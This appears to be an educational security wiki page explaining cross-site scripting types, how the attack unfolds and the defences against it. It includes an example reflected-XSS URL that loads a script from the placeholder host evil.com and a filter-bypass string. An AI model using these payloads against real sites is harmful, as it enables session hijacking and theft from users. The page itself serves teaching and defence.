# Cross-Site Scripting (XSS)

**XSS** lets an attacker inject malicious scripts into web pages viewed by other users. The victim's browser executes the injected code in the context of the trusted site — giving the attacker access to cookies, session tokens, and page content.

> XSS is consistently one of the most common CVE categories (OWASP Top 10). The root cause is untrusted data reaching the browser as executable code.

---

## Three types

### 1. Stored XSS (Persistent)

Malicious code is **saved** to the server (database, file, log, image metadata) and then loaded and rendered for every visitor.

- **Targets:** comment sections, user profiles, CMS content, blogs.
- **Why dangerous:** one injection hits every visitor automatically — no crafted link required.
- **Remediations:** output encoding on render, Content Security Policy, mail/DPI scanning.

### 2. Reflected XSS (Non-persistent)

Malicious code is embedded in a **URL or form parameter**. The server reflects it back in the response without storing it. The victim must be tricked into clicking the link (email, phishing, crafted URL).

```
http://site.com/search?query=<script src="http://evil.com/a.js"></script>
```

- **Targets:** search pages, error pages, any endpoint that echoes user input.
- **Attack flow:**
  1. Attacker crafts URL with embedded script.
  2. Victim clicks link → server reflects script → victim's browser executes it.
  3. Attacker's JavaScript runs in the victim's browser, stealing session tokens.

### 3. DOM-based XSS (Client-side)

The attack payload **never reaches the server**. Client-side JavaScript reads attacker-controlled data (e.g. from the URL fragment `#`) and writes it to the DOM, causing execution.

- Server response looks clean — server-side filters miss it entirely.
- Hard to detect because no server log entry is created.

---

## The attack pattern

```
Attacker injects malicious code
        ↓
Code stored or reflected into page
        ↓
Victim loads page → script executes in their browser
        ↓
Script sends sensitive data (cookies, tokens) to attacker's server
        ↓
Attacker hijacks victim's session
```

---

## Why it is still a problem

- The browser/server relationship is not strictly hierarchical — too much local execution.
- Self-modifying code (DOM/JavaScript) is hard to audit statically.
- Client-side DOM attacks are extremely difficult to detect.
- Proliferation of JavaScript libraries increases the attack surface.

---

## Defences

| Defence | What it does |
|---------|-------------|
| **Output encoding / HTML escaping** | Converts `<`, `>`, `"` etc. to HTML entities so they render as text, not code |
| **Input validation / sanitisation** | Strip or reject dangerous input at the boundary — but not a sole defence |
| **Content Security Policy (CSP)** | HTTP header that restricts which scripts a page may execute (see **[Concepts/CSP](Concepts/Content-Security-Policy)**) |
| **HTTPOnly cookie flag** | Prevents JavaScript from reading session cookies — majority of XSS attacks target these |
| **Whitelisting** | Only allow known-good values; reject everything else |
| **Blacklisting** | Block known-bad patterns — fragile, easily bypassed (e.g. `<scr<scriptipt>`) |

> **Filter bypass example:** a naive filter that removes `<script>` from `<scr<script>ipt src="...">` produces a valid `<script>` tag. Filters must re-apply until the output is clean.

---

## Tools

- **BeEF** (Browser Exploitation Framework) — hooks a victim's browser via XSS to run further attacks. See **[Tools/beef](Tools/beef)**.
- **Nikto2** — web server scanner that identifies XSS-vulnerable endpoints.
- **Xsspy** — XSS detection tool.
- **OWASP XSS Cheat Sheet** — comprehensive prevention reference.

---

## See also

- **[Concepts/Same-Origin-Policy](Concepts/Same-Origin-Policy)** — the boundary XSS bypasses
- **[Concepts/CSRF](Concepts/CSRF)** — related attack that abuses browser trust
- **[Concepts/Content-Security-Policy](Concepts/Content-Security-Policy)**
- **[Labs/Lab-03-Web-SQLi-and-Reverse-Shell](Labs/Lab-03-Web-SQLi-and-Reverse-Shell)**
